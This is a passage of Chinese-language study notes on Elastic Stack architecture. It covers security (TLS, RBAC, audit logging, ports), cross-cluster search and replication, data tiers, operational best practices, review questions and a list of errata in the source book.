- **一个 security role 决定用户在集群上的权限（read、write、manage 等）以及他们可以访问的资源（indices、documents、fields 等）。**
- **这种访问控制也被称为 RBAC（role-based access control），可用于实现索引级、文档级与字段级安全（field-level security）。**（回顾 **安全认证**）

##### 13.5.2 Protecting data while in transit（p419）

**数据在传输中的两个主要场景**：

1. **请求被发往 Elasticsearch 集群**：
   - **几乎所有与 Elasticsearch 的通信都通过集群的 REST API 进行**，包括**来自 agent 与 Logstash 的数据摄入**，以及**源自 Kibana 的交互式用户请求**。
   - **REST API 支持 TLS 以加密通信，防止架构上的网络嗅探与中间人（man-in-the-middle）攻击。**
   - **Kibana 也可配置为使用 TLS 来加密并校验到用户界面的通信。**
   - **Logstash、Beats 与 Elastic Agent 也支持多种加密的数据输入，以确保从数据源到摄入的全链路数据保持加密。**
2. **Elasticsearch 集群内节点之间的通信**：
   - **集群内的节点间通信通过 transport 协议进行，该协议可使用 TLS 加密。**

##### 13.5.3 Protecting data while at rest（p419）

- **数据被摄入后，存放在 data 节点上的数据目录中。**
- **保护静态数据免遭失陷（例如通过主机操作系统或接触存储介质）的最佳方式是使用操作系统级的磁盘加密控制。**
- **Elastic 在官方参考指南中推荐使用 `dm-crypt`，但任何基于磁盘的加密控制都应能达到同样效果。**

##### 13.5.4 Enforcing appropriate network segmentation between components（p420）

- **在 Elastic Stack 组件之间应用相应的网络分段与策略，只允许在经授权的端口与协议上通信。**
- **该做法限制了对手在失陷后的横向移动（lateral movement）。**
- **大多数端口可配置，默认如下（必背）**：

| 端口 | 用途 |
| --- | --- |
| **9200（明文 HTTP）/ 9243（TLS）** | **所有经授权的客户端与 Elasticsearch REST API 通信**（如你希望，可禁用明文通信） |
| **9300** | **Elasticsearch 节点之间的自定义 transport 协议通信** |
| **5601** | **用户访问 Kibana Web UI** |
| 按需配置 | **摄入与采集组件**的端口取决于所处理的数据源 |

> [!tip] 速记
> **9200/9243 = REST API（客户端）；9300 = 节点间 transport；5601 = Kibana UI。**

##### 13.5.5 Making your solution auditable and traceable（p420）

- **在 Elasticsearch 与 Kibana 上启用审计日志，可让管理员追踪与审计栈上相关的用户与安全活动。**
- **这些信息可用于：调查事件、对照可接受使用策略审计平台的使用情况、以及检测潜在的恶意用户活动。**

**Elasticsearch 启用审计日志**（p420）：在 `elasticsearch.yml` 中加入下面这行并重启实例：

```yaml
xpack.security.audit.enabled: true
```

- **审计文件会被写入每个 Elasticsearch 节点的配置目录（`/etc/elasticsearch/`）**，并且**可以用采集 agent 之一把它摄入 Elasticsearch**。
- **可记录的审计事件类型还可以进一步配置**：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/audit-event-types.html`

**Kibana 启用审计日志**（p421）：审计日志在 Kibana 上的工作方式与 Elasticsearch 类似。在 `kibana.yml` 中加入下面这行并重启实例：

```yaml
xpack.security.audit.enabled: true
```

- **来自 Elasticsearch 与 Kibana 的审计数据可结合使用，以获得跨栈关键安全与用户事件的端到端可见性。**

> [!warning] Note（p421，最佳实践）
> **最好维护一个独立的 Elastic 部署，用于采集你的生产 Elastic 部署的日志、指标与审计事件。**
> **这样即使生产集群当时不可用，管理员仍能访问这些数据用于调查与故障排查。**（即：**监控集群与被监控集群必须分离**）

#### 13.6 Architectures to handle complex requirements（p421）

**为什么需要专门架构**（p421）：

- **Elastic Stack 在部署与使用方式上极为灵活。**
- **遵循标准架构最佳实践时，Elasticsearch（及其他栈组件）可以在单一地理区域内做到高可用与容错。**
- **但由于集群内节点间通信对延迟与带宽的敏感要求，通常不可能部署一个跨多个地理区域的集群。** 这带来两大挑战：
  1. **标准架构集群无法抵御某个地理区域内的整体失效。**
  2. **其他地区的用户与数据会经历高延迟、支付更高的数据传输成本，并且部署的可用带宽更低。**
- **应对手段**：**cross-cluster search 可用于跨不同 Elasticsearch 集群联邦搜索；cross-cluster replication 可用于跨部署复制数据。**

##### 13.6.1 联邦搜索：跨不同 Elasticsearch 部署搜索（p422）

**为什么需要分层/联邦**（p421-422）：

- **标准架构模式的另一个特征是：你可以使用规格统一（uniformly sized and configured）的 data 节点来索引、搜索与存储数据。**
- **但根据用例不同，往往会对"搜索速度"以及"存储与检索该数据的成本"产生演进中的需求**（数据生命周期管理见第 4 章 **ILM**）。
- **对你的 Elasticsearch 集群使用分层架构，可以让团队根据数据的生命周期及其支撑的用例，做出正确的性能/成本权衡。** 这类架构**既能实现及时的数据摄入、搜索与调查，又能以极具成本效益的存储实现数据的长期保留**。

**Cross-cluster search 定义**（p422）：

- **Elasticsearch 上的跨集群搜索允许用户运行跨越一个或多个远程集群的搜索查询**，这些集群**可以位于多个地理位置、数据中心或云提供商**。
- **用户只与单个 Elasticsearch 集群交互，但透明地从多个远程集群检索信息。**
- **相比单集群内的节点间通信，跨集群搜索对延迟与带宽的要求更具弹性（more resilient）。**

**模式一：区域集群 + 跨全局数据搜索**（p423）

> [!info] 建议复习原书图表：第 423 页 - 图 13.6 Cross-cluster search for globally accessible data
> 核心结论：**每个区域各有一个集群，就近服务本地用户，同时可搜索其他区域的全局数据。**

| 特征 | 说明 |
| --- | --- |
| **A** | **集群部署在靠近用户与数据的位置，以获得低延迟访问** |
| **B** | **用户可以在自己的本地集群内搜索其他全球集群上的数据** |
| **C** | **搜索可配置为双向（bi-directional）** |
| **D** | **该架构能够应对地理区域之间可能不可靠的全球网络链路** |
| **E** | **Kibana 内容与集群配置可能需要在各集群间同步以保证一致性** |
| **F** | **每个区域可以完全掌控自己的集群，并按区域内的负载合理规划规模与扩展** |

**模式二：集群靠近数据生产方 + 中央集群负责搜索**（p424）

> [!info] 建议复习原书图表：第 424 页 - 图 13.7 Cross-cluster search for a centrally federated search
> 核心结论：**数据就地落在各区域集群（避免搬运海量数据），中央集群只负责联邦执行查询与聚合。**

| 特征 | 说明 |
| --- | --- |
| **A** | **集群部署在靠近数据生成处**（同一云提供商或数据中心），**以避免搬运海量数据** |
| **B** | **用户通过一个中央搜索集群访问数据，该集群可跨任意全球集群发起联邦搜索请求** |
| **C** | **搜索是双向的。中央集群不一定存储数据，而是用于执行查询与聚合** |
| **D** | **Kibana 内容与用例只需在中央集群上配置** |
| **E** | **中央集群是该全局架构的单点故障**；**并且可能需要相应扩展以高性能地承载所有用户流量** |

> [!tip] 对比记忆
> **模式一（区域集群互联）**：配置需双向同步、无单点故障、每区自治；**模式二（中央联邦）**：Kibana 只需配一处、但有中心单点故障、中央集群必须够大。

- **可以在 Elasticsearch 上配置 remote cluster 来运行跨集群搜索请求**。参考：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/modules-cross-cluster-search.html`

##### 13.6.2 跨部署复制数据（Cross-cluster replication，p424）

- **跨集群复制允许你在远程部署上复制 Elasticsearch 索引。**
- **被复制的数据随后可供用户（他们可能在地理位置上更靠近远程集群，因而延迟更低）用于搜索与聚合。**
- **跨集群复制使用 leader 与 follower 索引的概念**：
  - **索引（写入）操作在 leader 索引上执行。**
  - **follower 索引轮询（poll）leader 索引以获取任何更新，并复制收到的任何变更。**

**模式一：独立地理区域的灾难恢复**（p425）

> [!info] 建议复习原书图表：第 425 页 - 图 13.8 Cross-cluster replication being used for active/passive disaster recovery
> 核心结论：**CCR 常驻复制 → 可实现相对较低的 RPO，是"active/passive DR"的典型实现。**

| 特征 | 说明 |
| --- | --- |
| **A** | **主集群中的数据被复制到独立地理区域的 secondary 集群**，**在灾难场景中提供区域级冗余** |
| **B** | **用户通常访问其所在区域的主集群数据；secondary 集群在灾难时可作为回退** |
| **C** | **由于 CCR 持续活动、不断把变更复制到故障转移区域，可以实现相对较低的 RPO** |
| **D** | **若主区域不可用，用户与工作负载可即时切换到 secondary 区域以保证连续性** |
| **E** | **内容与设置需要周期性在两个集群间同步** |
| **F** | **故障转移模式激活时，secondary 集群的资源可被拉起以支撑用户工作负载** |

**模式二：为跨地理区域分散的用户改善搜索延迟与数据访问**（p426）

> [!info] 建议复习原书图表：第 426 页 - 图 13.9 Cross-cluster replication being used for active/active disaster recovery
> 核心结论：**两地集群都被本区用户使用、并互相复制对方数据 → 低延迟 + 互为灾备（active/active）。**

| 特征 | 说明 |
| --- | --- |
| **A** | **两个区域的集群都被本区域用户活跃使用** |
| **B** | **每个集群的数据在对方集群上复制，供用户低延迟访问** |
| **C** | **正常运行时，索引与搜索工作负载可设置在区域内的集群上** |
| **D** | **若另一个集群失效或暂时不可用，索引与搜索可切换到其中一个集群** |
| **E** | **正常运行时，两个集群都需要保持拉起状态并配备资源** |

- CCR 配置参考：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/ccr-getting-started-tutorial.html`

> [!warning] 易错点
> **CCR 的 leader/follower 是"follower 主动 poll leader"的拉取模型**（不同于 Logstash/Beats 的 push 模型），**follower 索引是只读的**——写入必须发生在 leader 上。

##### 13.6.3 为你的部署使用分层数据架构（p427）

**内存与存储的关系（必背）**（p427）：

- **Elasticsearch 支持 data 节点的分层架构，允许团队为其数据与用例选择性价比最优的硬件配置。**
- **由于提供快速搜索能力所需的数据结构存放在堆上，Elasticsearch 节点主要是内存受限（memory-bound）的。**
- **每 1 GB 堆内存，都由磁盘上相应数量的 GB 作为后盾，用于存放每个被索引文档的完整 source body。这被称为 memory to storage ratio（内存:存储比），它决定了应分配给一个节点的总存储容量。**

| 内存类型 | 管理方式 | 建议 |
| --- | --- | --- |
| **Heap memory** | **由 JVM 分配与垃圾回收**；Elasticsearch 在堆上为全文搜索与其他集群功能分配数据结构 | **单个 Elasticsearch 节点上堆内存不应超过 31 GB** |
| **Filesystem cache** | **由操作系统管理**，Elasticsearch 用它**存储与缓存 term、聚合等临时数据结构** | **应大致与堆内存大小相同** |

> [!note] 核心数字（p427）
> **这意味着 Elasticsearch 节点的最大推荐规格是 62 GB：31 GB 分配给堆，31 GB 预留给 filesystem cache。**
> 你可能还需要**为主机 OS 与相关服务预留一部分内存**，以确保所有必需组件都分配到足够资源。

**memory:storage 比例换算示例**（p427）：

- **比例为 1:30 的节点，每 1 GB 内存可存储 30 GB 数据。**
- **若使用 64 GB 的计算实例，其中 58 GB 内存分配给 Elasticsearch（6 GB 预留给主机操作系统），则该节点应分配 `1.74 TB` 磁盘用于数据存储。**
- **比例越高 → 每 GB RAM 能存越多数据。一般而言，较小的比例意味着高性能节点、每 GB 存储成本更高；较大的比例意味着性能较慢，但每 GB 存储更便宜。**
- **Elasticsearch 的 data tiers 正是利用不同的 memory:storage 比例，在你的数据性能与价格之间做权衡；而 **ILM** 可以随数据老化把索引在各 data tier 之间移动。**

**四层 data tier 对照（必背表）**（p428-430）：

| Tier | 定位 | memory:storage | 58 GB 节点可存 | 介质/副本策略 |
| --- | --- | --- | --- | --- |
| **Hot** | **为超快的数据摄入与搜索性能而设计**；除处理所有索引请求外，还要承载**需要亚毫秒级（sub-millisecond）搜索与聚合性能**的索引；**可支撑实时检测、机器学习任务与实时监控仪表盘** | **1:30** | **1.74 TB** | **高性能 SSD 或 NVMe**；**hot 节点运行成本可能相当高**，尤其在需要长期保留大量数据时 |
| **Warm** | **为"不再被写入、但仍被定期搜索"的索引设计**；应能从容支撑**监控仪表盘、可视化、报表与机器学习任务**，并支持**实时数据探索与调查工作流** | **1:150** | **8.7 TB** | **更大更便宜的 SSD 或网络附加磁盘**；**通常保留一个副本分片**以兼顾容错与搜索性能 |
| **Cold** | **为访问频率低于 warm 层、且用例对相对较慢的搜索响应有更好容忍度的索引设计**；**硬件配置通常与 warm 节点相同** | **1:150 ~ 1:300** | **8.7 TB ~ 17.4 TB** | **通过去掉副本分片、只保留主分片来实现成本优化**——**这实际上使 cold 节点的存储容量相比 warm 节点翻倍**；**若需要，用 Snapshot 恢复失效或丢失的主分片** |
| **Frozen** | **为大量数据的长期保留需求设计**，做法是**让实时搜索请求可以直接在 Elasticsearch Snapshot 上执行** | **1:1500** | 数据保留在对象存储上的 snapshot repository 中，**frozen 节点不需要大磁盘** | **Snapshot 通常存放在极廉价且持久的对象存储（AWS S3、Google Cloud Storage）**；**frozen 节点可无缝地在 Snapshot 上运行搜索请求，无需重建索引或拉取大快照**；**基于磁盘的缓存用于加速对给定索引段的后续搜索请求**，**大型 frozen 节点推荐最大 1 TB 的磁盘缓存** |

> [!info] 建议复习原书图表：第 428 页 - 图 13.10 Data tiers and the use cases they support
> 核心结论：**"越老的数据越慢、越便宜"**——ILM 把索引沿 hot → warm → cold → frozen 迁移，用分层硬件兑现这条曲线。

> [!warning] 易错点（p429-430）
> - **cold 层"硬件同 warm、容量翻倍"靠的是去掉副本，而不是换更大的盘。**
> - **frozen 层仍受分配给 Elasticsearch 实例的内存约束**（"Cold nodes are still bound by the memory..."，此原则同样适用于 frozen 的查询能力）。
> - **frozen 节点支持数据探索与调查工作流，但搜索响应相对较慢**；**基于磁盘的缓存可以显著加快对同一索引、同一时间范围的后续搜索请求**。

#### 13.7 成功实施 Elastic Stack 部署（p430）

> [!abstract] 本节定位
> **设计并实施了正确的架构之后，运行与维护部署时的运维最佳实践同样重要。** 大规模 IT 平台的通用考量（补丁/漏洞管理、特权访问管理、QoS/配额管理等）依然适用，**本节聚焦在你刚开始 Elastic Stack 之旅时，能够快速见效、提升运维韧性与流程的几项实践**。

##### 13.7.1 Monitoring and observing Elastic Stack components（p430）

- **必须考虑 Elastic Stack 的关键组件如何作为更广泛 IT 环境的一部分被监控与观测。**
- **Elastic Beats Agents 自带开箱即用的模块**，可为 **Elasticsearch、Kibana、Logstash 以及 Beats 自身**采集日志与指标。
- **Kibana 的 Stack monitoring 界面可用于从集群全局视角查看部署的健康与性能、资源使用情况与容量。**
- **最佳实践：使用一套专用的 Elastic 部署来承载监控用例**——这样**即使你的主 Elastic 部署失效或不可用，日志与监控指标依然可用于调查**。**这套专用监控集群通常可以监控组织内用于不同用例或环境的多个 Elastic 部署。**
- 参考：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/monitor-elasticsearch-cluster.html`
- **日志与监控数据采集上来后，还应考虑告警用例**以辅助集群运维。**常见告警用例：整体资源使用率过高、磁盘容量预警、日志中关键错误数超过阈值。**

> [!tip] 记忆锚点
> 书中两次强调"**分离**"：**① 用一个独立 Elastic 部署做监控（p430-431）；② 用一个独立 Elastic 部署采集生产环境的审计日志（p421 Note）**。两者目的相同——**生产集群挂了也要能查到数据**。

##### 13.7.2 Configuring the appropriate security and access control mechanisms（p431）

- **Elasticsearch 与 Kibana 提供一系列用于访问控制、认证与授权的安全特性。**
- **最佳实践：使用外部目录服务或用户管理系统来管理 Elastic Stack 上用户的身份与认证。** 这样**可以轻松、一致地把新用户接入 Elastic Stack，同时挂接到既有的 IT 供给（provisioning）与特权访问管理流程**。
- **常用认证提供方：Active Directory、LDAP、SAML、OIDC。**
  - 参考：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/setting-up-authentication.html`
- **用户通过认证后，由 Elasticsearch 上的 security role 决定其在部署上的访问权限。**
  - **角色定义用户在系统上的权限与特权，包括对集群上 indices、fields 甚至 documents 的细粒度控制。**
  - **角色还可以决定用户登录时可访问 Kibana 上的哪些应用与 space。**
  - 参考：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/authorization.html`
- **建议在你的平台上定义一组标准角色**，以服务你所需要的各类用户。**角色可通过 Elasticsearch 上的 role mapping 配置映射到用户**。示例：**AD 组 `app-team-1` 中的用户可以被映射到名为 `developers-read` 的角色**，并持有恰当的系统访问级别。

##### 13.7.3 Benchmarking and capacity planning Elastic Stack deployments（p432）

- **Elastic Stack 各组件的性能与吞吐可能因底层硬件、配置以及所运行的数据/用例性质而差异很大。因此，对部署的性能吞吐与容量只能做估算（estimate）。**
- **对部署做基准测试（benchmarking）是以数据驱动方式理解部署能力、从而支撑容量、扩展与规格（sizing）决策的好办法。**
- **Elasticsearch 本身可以被基准测试**，以理解在你的基础设施上不同集群配置与数据类型的性能特征。
- **Rally 是一个开源的宏观基准测试（macro-benchmarking）工具，可用于在你的 Elasticsearch 集群上运行详细的性能测试。**
  - **Rally 自带各种 track，代表不同类型的数据集（与用例）供你测试。**
  - **它还会导出详细的性能统计与指标**，供团队围绕集群做出明智决策。
  - 文档：`https://esrally.readthedocs.io/en/stable/`
- **端到端的栈也可以通过模拟工作负载来做性能测试**——从数据采集/转换，到摄入与搜索。做法是**在测试或 QA 环境上以不同阈值模拟生成负载的流量**，以确保系统能够承载你的应用或环境的预测需求。**从 Elastic Stack 组件采集到的监控指标可用于理解测试结果。**

##### 13.7.4 Upgrading Elastic Stack components（p432）

- **Elastic Stack 组件通常遵循 3 个月一个新版本发布的周期。**
- **新版本通常带来 bug 与漏洞修复、性能改进，以及你可以在用例中利用的新特性。因此建议遵循定期的升级节奏（regular upgrade cadence）。**
- **长时间不升级栈组件，会增加未来升级遇到兼容性问题的风险，或者导致升级到某个有吸引力的版本时破坏性变更过多。**
- **可以对 Elasticsearch 集群执行滚动升级（rolling upgrades）以实现零停机升级。**
- **如果你有多个 Kibana 实例，也可以逐个升级**，以确保维护期间用户对系统的访问不中断。
- **Elasticsearch 与 Kibana 通常应保持在相同的发布版本**，因为它们**彼此高度依赖**。
- 兼容性矩阵：`https://www.elastic.co/support/matrix#matrix_compatibility`
- 升级指南：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/setup-upgrade.html`

> [!question] 第 13 章自测
> 1. **99.9% SLA 对应多少宕机时间？** master 节点与 data 节点各需跨几个可用区？为什么"3 个 master 分布在 2 个 AZ"不够？
> 2. **Elasticsearch 节点间网络的最低要求是什么？为什么不建议跨广域地域部署单集群？**
> 3. **写入扩展与读取扩展的可调整性有何差异？主分片数能否改？副本数能否改？**
> 4. **磁盘水位线 85% / 90% / 95% 分别触发什么行为？**
> 5. **缩容前为什么要先"腾空分片"？**
> 6. **RTO 与 RPO 分别定义什么？active/active 与 active/passive 各在成本与 RTO/RPO 上如何取舍？**
> 7. **Snapshot 的 5 条特性是什么？为什么它是增量的？SLM 管什么？**
> 8. **Elastic Stack 的认证方式有哪些？RBAC 能细到什么粒度？**
> 9. **9200 / 9243 / 9300 / 5601 各是什么端口？**
> 10. **审计日志如何在 Elasticsearch 与 Kibana 上开启？为什么建议用独立部署采集？**
> 11. **跨集群搜索的两种模式各自的优缺点是什么？CCR 的 leader/follower 如何工作？**
> 12. **heap 与 filesystem cache 各应多大？四层 tier 的 memory:storage 比例与 58GB 节点容量分别是多少？cold 为何容量翻倍？frozen 如何实现低成本长期保留？**
> 13. **升级周期多长？为何 ES 与 Kibana 必须同版本？**

#### 13.8 Summary（p433）

> [!abstract] 第 13 章总结 + 全书收尾
> 1. **先看如何架构与部署 Elastic Stack 组件，以满足现代 IT 环境中常见的非功能性需求（高可用、可扩展、灾难可恢复、安全）**，并理解各组件的特性以及如何部署它们来达成这些需求。
> 2. **再看更复杂的专门架构**：**跨集群搜索**如何实现跨部署（可能跨地理区域）的联邦搜索；**跨集群复制**如何实现多区域 DR，同时改善全球分散用户的访问速度与延迟。
> 3. **然后是用分层数据架构**，帮助团队在"性能 vs 成本"上做出正确权衡，以处理大量数据并长期保留。
> 4. **最后是成功实施 Elastic Stack 部署的考量与运维最佳实践。**
> 5. **作者寄语**：**Elastic Stack 极其灵活、用途广泛，可用于搜索、安全与可观测性领域的广泛用例**；**核心技术也具备足够的可扩展性，让你可以在开箱即用的三大方案之外构建自己的解决方案**。**"开始（Getting started）是旅程中最难的部分。"**

---

## 复习检查清单

> [!question] 全书自测（按章节顺序，闭卷自答；答不出就回跳对应页码）
> **Section 1 核心组件**
> 1. Elastic Stack 的版本演进与命名由来？**为什么没有 Elasticsearch 4.x**？（p4-5）
> 2. 四大核心组件 + Elastic Agent / Fleet Server / APM Server 各自职责？（p4-5、p20、p275）
> 3. 三大解决方案各自包含哪些应用？（Enterprise Search / Security / Observability，p24-26）
> 4. 手动安装的三种方式（apt / rpm / tar+systemd）与关键命令？（p28-35）
> 5. **JVM heap 的分配规则？为什么不要超过 31 GB？**（p39、p427）
> 6. `elasticsearch.yml` 与 `kibana.yml` 的最小必要配置项有哪些？（p38-41）
> 7. 编排选项：Ansible（playbook/role/inventory）、ECE、ECK 各自解决什么问题？（p42-62）
>
> **Section 2 使用 Elastic Stack**
> 8. **主分片与副本分片的作用？分片大小建议是多少？**（p69-71）
> 9. **显式 ID vs 自动生成 ID 的差别与性能影响？为什么自动 ID 更快？**（p75）
> 10. **动态映射 vs 显式映射？映射一旦设定能否修改？**（p76-79）
> 11. **keyword vs text 的本质区别？object 被扁平化的后果？nested 的 3 个代价？join 的约束？**（p79-93）
> 12. **索引模板 / data stream / backing index / write alias / rollover 的关系？**（p93-96、p125-130）
> 13. **节点角色有哪些？master 候选节点为什么必须是奇数？voting-only 的作用？**（p97-99）
> 14. Query DSL 七类场景分别用什么查询？（term / terms+lookup / match / multi_match / match_phrase / range / bool / nested / wildcard / has_parent-has_child，p104-110）
> 15. **聚合两类各有哪些？`size=0` 的作用？Painless 脚本怎么写？**（p114-120）
> 16. **ILM 四阶段与 rollover 条件？bootstrap index 为什么必需？**（p124-127）
> 17. **Ingest pipeline 常用 processor 有哪些？Enrich policy 为何必须 `_execute`？**（p130-141）
> 18. **Watcher 的 5 个组成部分？它与 Kibana Alerting 的区别？**（p141-152）
> 19. **无监督 vs 有监督 ML 的用例差异？混淆矩阵四个格如何读？**（p157-178）
> 20. **各 Beat 的分工与关键配置**（Filebeat 模块 / Metricbeat 分级 period / Auditbeat auditd / Heartbeat  monitors / Packetbeat `interfaces.device`，p185-207）
> 21. **Logstash 的 push vs pull 模型？为什么它不成集群？`pipeline.batch.size` / `batch.delay` 默认值？**（p208-212）
> 22. **Logstash 常用 filter 插件与 `%{COMBINEDAPACHELOG}`？aggregate 的 `task_id` + `push_map_as_event_on_timeout` 用法？**（p213-233）
> 23. **Kibana 数据视图（原 index pattern）的关键点？Canvas 与 Lens 的差别？Maps 的 term join？**（p240-258）
>
> **Section 3 构建解决方案**
> 24. **分词 vs 归一化？standard tokenizer / standard analyzer / english analyzer 的差异？分析器对称性的要求？**（p297-300）
> 25. **自动补全为什么要用 `completion` 类型的 multi-field？term suggester 的用途？**（p306-311）
> 26. **分页公式 `from=(page-1)*size`？对 text 字段排序为什么必须用 `.keyword`？**（p314-318）
> 27. **可观测性的四层模型与四类信号（metrics/logs/traces/RUM+synthetics）？**（p322-363）
> 28. **APM 的数据模型（span/transaction/error/metric）？Service Map 与分布式追踪？**（p349-359）
> 29. **安全侧 6 类检测规则与 EDR 的 4 类威胁控制？**（p376-405）
>
> **Section 4 架构**
> 30. **高可用：master 3 AZ / data ≥2 AZ；`<15 ms` 延迟、>1 Gbps 带宽？**（p409-410）
> 31. **扩展：主分片不可变 vs 副本可动态调整；磁盘 85/90/95% 水位线？**（p412-413）
> 32. **DR：RTO / RPO；active/active vs active/passive；Snapshot 的增量特性？**（p414-418）
> 33. **安全：认证机制、RBAC 粒度、端口表、审计开关？**（p418-421）
> 34. **分层：62 GB 节点上限、四层 memory:storage 比例与容量？**（p427-430）

> [!warning] 高频易错点速查（原书笔误与矛盾，复习时不要被绕进去）
> - p29 Note 写 7.10.0，但命令用 8.0.0；p36 `curl localhost:9200` 返回 `"number":"8.0.0"` 却带 7.10 的 `lucene_version 8.7.0` / `build_date 2020-11-09`。
> - p18 Winlogbeat 少字母（"applicatio"）；p76 `country` 应配 `country.keyword` 而非 `city.keyword`。
> - p127 `"index.lifecycle.name": "logs-policy "` 结尾多一个空格；p145/p146 `current-time` pipeline 重复出现。
> - p173 "model_id will defer" 应为 **differ**；p177 文件名 `webapp-password-spraying-attemps.csv` 应为 **attempts**。
> - p240 "pane-pane-of-gearch" 应为 **pane of glass**；p266 Australia geo_shape 经度 -247/-205 **超出 [-180,180] 合法范围**。
> - p317 排序示例 `"order":"asc"` 与"最高评分优先"矛盾（应为 desc），且第二个示例索引名用了 `recipes-new` 而非 `recipes`。
> - p328 `"transaction.issuing_bank "` 键名尾部多空格；p362 synthetics 镜像标签 `elastic-agent-complete:7.15.0` 与全书 8.0 版本不一致。

## 相关笔记

- **Elasticsearch** —— 分片/映射/节点角色/查询 DSL/聚合/ILM
- **Logstash** —— 实例与管道、input/filter/output 插件、持久化队列
- **Kibana** —— 数据视图、Discover/Dashboard/Lens/Canvas/Maps、告警与动作
- **Beats** —— Filebeat / Metricbeat / Auditbeat / Heartbeat / Packetbeat
- **Elastic Agent** —— 统一代理、Fleet Server 与 agent policy、集成
- **索引模板** —— index template / data stream / backing index
- **ILM** —— 生命周期策略、rollover、data tiers
- **Ingest Pipeline** —— processor、Enrich policy、runtime fields
- **安全认证** —— TLS、RBAC、role mapping、审计日志
- [[可观测性]] —— metrics/logs/traces、APM、RUM、synthetic monitoring
- **SIEM** —— 检测规则类型、MITRE ATT&CK、EDR、威胁狩猎
- **机器学习** —— 异常检测、Data Frame Analytics、推理 processor
- [[ELK]] —— Elastic Stack 总览与部署编排

